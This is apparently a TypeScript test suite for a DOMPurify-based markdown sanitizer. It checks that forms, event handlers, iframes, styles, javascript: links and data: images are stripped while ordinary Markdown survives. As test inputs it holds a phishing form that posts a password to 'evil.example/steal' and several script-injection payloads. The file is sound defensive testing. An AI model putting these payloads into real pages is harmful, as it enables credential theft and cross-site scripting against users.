import assert from "node:assert/strict";
import { test } from "node:test";
import DOMPurify from "dompurify";
import { JSDOM } from "jsdom";
import { marked } from "marked";
import { markdownSanitizer } from "./markdownSanitizer.ts";

const window = new JSDOM("").window as unknown as Window & typeof globalThis;
const sanitizeToDom = markdownSanitizer(DOMPurify(window));
const sanitize = (html: string) => {
  const root = window.document.createElement("div");
  root.append(sanitizeToDom(html));
  return root.innerHTML;
};
const render = (source: string) => sanitize(marked.parse(source, { async: false, breaks: true, gfm: true }));

test("a phishing form loses its form and its controls, the text stays", () => {
  const html = sanitize(
    '<form action="https://evil.example/steal" method="post"><p>Session expired</p><input type="password" name="p"><button>Sign in</button><select><option>x</option></select><textarea>t</textarea></form>',
  );
  for (const part of ["<form", "<input", "<button", "<select", "<textarea", "action=", "evil.example"]) assert.ok(!html.includes(part), `${part} in ${html}`);
  assert.ok(html.includes("Session expired"));
});

test("styling is dropped: style elements and attributes, classes, ids, event handlers, frames", () => {
  const html = sanitize('<style>body{display:none}</style><p style="position:fixed" class="topbar" id="x" onclick="alert(1)">hi</p><iframe src="https://evil.example"></iframe><svg><circle/></svg>');
  assert.equal(html, "<p>hi</p>");
});

test("a javascript link is neutralised, a normal link opens in a new tab", () => {
  assert.ok(!render("[x](javascript:alert(1))").includes("javascript:"));
  const html = render('[site](https://example.com "t")');
  assert.ok(html.includes('href="https://example.com"'));
  assert.ok(html.includes('title="t"'));
  assert.ok(html.includes('target="_blank"'));
  assert.ok(html.includes('rel="noopener noreferrer"'));
});

test("what Markdown produces survives", () => {
  const html = render(
    [
      "# Title",
      "",
      "**bold** *em* ~~del~~ `code` and a line",
      "break",
      "",
      "> quote",
      "",
      "1. one",
      "2. two",
      "",
      "| a | b |",
      "|:-:|---|",
      "| 1 | 2 |",
      "",
      "---",
      "",
      "```",
      "pre",
      "```",
      "",
      '![shot](/api/attachments/abc "cap")',
    ].join("\n"),
  );
  for (const part of ["<h1", "<strong>", "<em>", "<del>", "<code>", "<br>", "<blockquote>", "<ol>", "<table>", "<thead>", "<tbody>", 'align="center"', "<hr>", "<pre>"]) {
    assert.ok(html.includes(part), `${part} missing in ${html}`);
  }
  assert.ok(html.includes('src="/api/attachments/abc"') && html.includes('alt="shot"') && html.includes('title="cap"'));
});

test("an image with a data: address loses it, one from the attachments keeps it", () => {
  assert.ok(!sanitize('<img src="data:image/png;base64,AAAA" alt="x">').includes("src="));
  assert.ok(sanitize('<img src="/api/attachments/abc">').includes('src="/api/attachments/abc"'));
});

test("task list checkboxes stay, always disabled; other inputs go", () => {
  const html = render("- [x] done\n- [ ] open");
  assert.equal(html.match(/<input[^>]*type="checkbox"/g)?.length, 2);
  assert.equal(html.match(/disabled/g)?.length, 2);
  assert.ok(!sanitize('<input type="checkbox" name="x">').includes("name="));
  assert.ok(!sanitize('<input type="text" value="x">').includes("<input"));
});
